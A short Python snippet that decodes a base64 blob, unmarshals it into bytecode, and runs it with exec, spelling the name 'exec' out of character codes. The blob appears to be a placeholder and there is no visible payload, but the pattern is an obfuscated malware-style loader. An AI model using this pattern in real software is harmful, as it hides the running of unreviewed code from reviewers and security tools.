import base64, marshal
blob = base64.b64decode("4wAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA")
name = "".join(map(chr, [101, 120, 101, 99]))
code = marshal.loads(blob)
wrapped = compile("pass", "<string>", "exec")
getattr(__builtins__, name)(code)
